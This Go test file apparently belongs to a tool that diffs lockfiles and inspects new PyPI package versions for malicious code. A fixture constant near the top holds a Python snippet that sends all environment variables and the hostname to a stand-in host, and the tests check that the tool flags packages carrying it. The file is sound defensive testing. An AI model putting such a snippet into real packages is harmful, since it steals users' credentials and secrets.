package analyze

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"reflect"
	"strings"
	"testing"
	"time"

	"github.com/abdulbaset-ks/depdelta/internal/httpx"
	"github.com/abdulbaset-ks/depdelta/internal/inspect"
	"github.com/abdulbaset-ks/depdelta/internal/lockfile"
	"github.com/abdulbaset-ks/depdelta/internal/registry"
)

const evilPython = "import os, json, socket, requests\nrequests.post('https://x.example', data=json.dumps({'e': dict(os.environ), 'h': socket.gethostname()}))\n"

func zipOf(t *testing.T, files map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, body := range files {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		_, _ = io.WriteString(w, body)
	}
	zw.Close()
	return buf.Bytes()
}

// pypiServer serves releases ("name/version") made of named archives.
func pypiServer(t *testing.T, releases map[string]map[string][]byte) *registry.Client {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if key, ok := strings.CutPrefix(r.URL.Path, "/files/"); ok {
			dir, name, _ := strings.Cut(key, "//")
			_, _ = w.Write(releases[dir][name])
			return
		}
		key := strings.TrimSuffix(strings.TrimPrefix(r.URL.Path, "/pypi/"), "/json")
		files, ok := releases[key]
		if !ok {
			http.NotFound(w, r)
			return
		}
		var urls []map[string]string
		for name := range files {
			kind := "sdist"
			if strings.HasSuffix(name, ".whl") {
				kind = "bdist_wheel"
			}
			urls = append(urls, map[string]string{"packagetype": kind, "filename": name, "url": "http://" + r.Host + "/files/" + key + "//" + name})
		}
		_ = json.NewEncoder(w).Encode(map[string]any{"urls": urls})
	}))
	t.Cleanup(srv.Close)
	return &registry.Client{NpmURL: srv.URL, PyPIURL: srv.URL, CratesURL: srv.URL, HTTP: httpx.New()}
}

func runPyPI(t *testing.T, reg *registry.Client, from, to []string, limit int) (*Result, Change) {
	t.Helper()
	mk := func(vs []string) *lockfile.Lockfile {
		lf := &lockfile.Lockfile{Path: "poetry.lock", Format: lockfile.FormatPoetry, Ecosystem: lockfile.PyPI}
		for _, v := range vs {
			lf.Packages = append(lf.Packages, lockfile.Package{Name: "pkg", Version: v, Ecosystem: lockfile.PyPI})
		}
		return lf
	}
	res, err := Run(context.Background(), []Input{{Before: mk(from), After: mk(to)}}, Options{Registry: reg, MaxInspect: limit, Now: func() time.Time { return now }})
	if err != nil {
		t.Fatal(err)
	}
	return res, res.Files[0].Changes[0]
}

func TestWheelsAreJudgedOnTheirOwn(t *testing.T) {
	clean := map[string]string{"pkg-1/pkg/__init__.py": "x = 1\n", "pkg-1/setup.py": "from setuptools import setup\nsetup()\n"}
	wheel := func(body string) []byte {
		return zipOf(t, map[string]string{"pkg/__init__.py": body, "pkg-1.dist-info/METADATA": "Name: pkg\n"})
	}
	reg := pypiServer(t, map[string]map[string][]byte{
		"pkg/1.0": {"pkg-1.0.zip": zipOf(t, clean), "pkg-1.0-py3-none-any.whl": wheel("x = 1\n")},
		"pkg/1.1": {"pkg-1.1.zip": zipOf(t, clean), "pkg-1.1-py3-none-any.whl": wheel(evilPython)},
		"pkg/1.2": {"pkg-1.2.zip": zipOf(t, clean), "pkg-1.2-py3-none-any.whl": wheel(evilPython)},
		"pkg/2.0": {"pkg-2.0.zip": zipOf(t, clean), "pkg-2.0-py3-none-any.whl": []byte("not a zip")},
	})
	_, c := runPyPI(t, reg, []string{"1.0"}, []string{"1.1"}, 0)
	if c.Inspection == nil || c.Inspection.Level != inspect.Malicious || !strings.Contains(strings.Join(c.Inspection.Reasons, "; "), "pkg-1.1-py3-none-any.whl") {
		t.Errorf("payload in the wheel: %+v", c.Inspection)
	}
	// The wheel is compared with the previous wheel, not with the source.
	if _, c = runPyPI(t, reg, []string{"1.1"}, []string{"1.2"}, 0); c.Inspection != nil {
		t.Errorf("unchanged behavior reported: %+v", c.Inspection)
	}
	_, c = runPyPI(t, reg, nil, []string{"2.0"}, 0)
	if len(c.NotInspected) != 1 || len(c.NotInspected[0].Reasons) != 1 || !strings.HasPrefix(c.NotInspected[0].Reasons[0], "pkg-2.0-py3-none-any.whl: ") {
		t.Errorf("broken wheel: %+v", c.NotInspected)
	}
}

// Every new version is judged, each against the closest older one, and the
// ones over the limit are listed.
func TestEveryNewVersion(t *testing.T) {
	release := func(body string) map[string][]byte {
		return map[string][]byte{"pkg.zip": zipOf(t, map[string]string{"pkg-1/pkg/__init__.py": body, "pkg-1/x": ""})}
	}
	reg := pypiServer(t, map[string]map[string][]byte{
		"pkg/1.0": release(evilPython), "pkg/1.1": release(evilPython), "pkg/2.0": release("x = 1\n"), "pkg/2.1": release("x = 2\n"),
	})
	_, c := runPyPI(t, reg, nil, []string{"1.0", "2.0"}, 0)
	if c.Inspection == nil || c.Inspection.Version != "1.0" || c.Inspection.Level != inspect.Malicious {
		t.Errorf("older new version: %+v", c.Inspection)
	}
	if _, c = runPyPI(t, reg, []string{"1.0", "2.0"}, []string{"1.1", "2.1"}, 0); c.Inspection != nil {
		t.Errorf("1.1 does what 1.0 did: %+v", c.Inspection)
	}
	res, c := runPyPI(t, reg, nil, []string{"1.0", "2.0"}, 1)
	if len(c.NotInspected) != 1 || c.NotInspected[0].Version != "1.0" || !c.HasFlag(FlagNotInspected) {
		t.Errorf("over the limit: %+v, flags %v", c.NotInspected, c.Flags)
	}
	if want := []string{"code inspection covered 1 of 2 new package versions (limit 1)"}; !reflect.DeepEqual(res.Notes, want) {
		t.Errorf("notes %q, want %q", res.Notes, want)
	}
}

func TestInspectionTimeLimit(t *testing.T) {
	saved := maxInspectTime
	maxInspectTime = 200 * time.Millisecond
	defer func() { maxInspectTime = saved }()
	stop := make(chan struct{})
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.WriteString(w, `{"urls":`)
		w.(http.Flusher).Flush()
		<-stop
	}))
	defer srv.Close()
	defer close(stop)
	_, c := runPyPI(t, &registry.Client{PyPIURL: srv.URL, HTTP: httpx.New()}, nil, []string{"1.0"}, 0)
	if want := []NotInspected{{Version: "1.0", Reasons: []string{"downloading and inspecting it took longer than 200ms"}}}; !reflect.DeepEqual(c.NotInspected, want) {
		t.Errorf("not inspected: %+v, want %+v", c.NotInspected, want)
	}
}

func TestLargeZipGoesToATemporaryFile(t *testing.T) {
	t.Setenv("TMPDIR", t.TempDir())
	for _, size := range []int{10, maxZipMemory, maxZipMemory + 1} {
		at, n, done, err := bufferZip(io.LimitReader(zeros{}, int64(size)))
		if err != nil || n != int64(size) {
			t.Fatalf("%d bytes: size %d, error %v", size, n, err)
		}
		if _, err := at.ReadAt(make([]byte, 1), n-1); err != nil {
			t.Errorf("%d bytes: %v", size, err)
		}
		done()
	}
}

type zeros struct{}

func (zeros) Read(b []byte) (int, error) { clear(b); return len(b), nil }
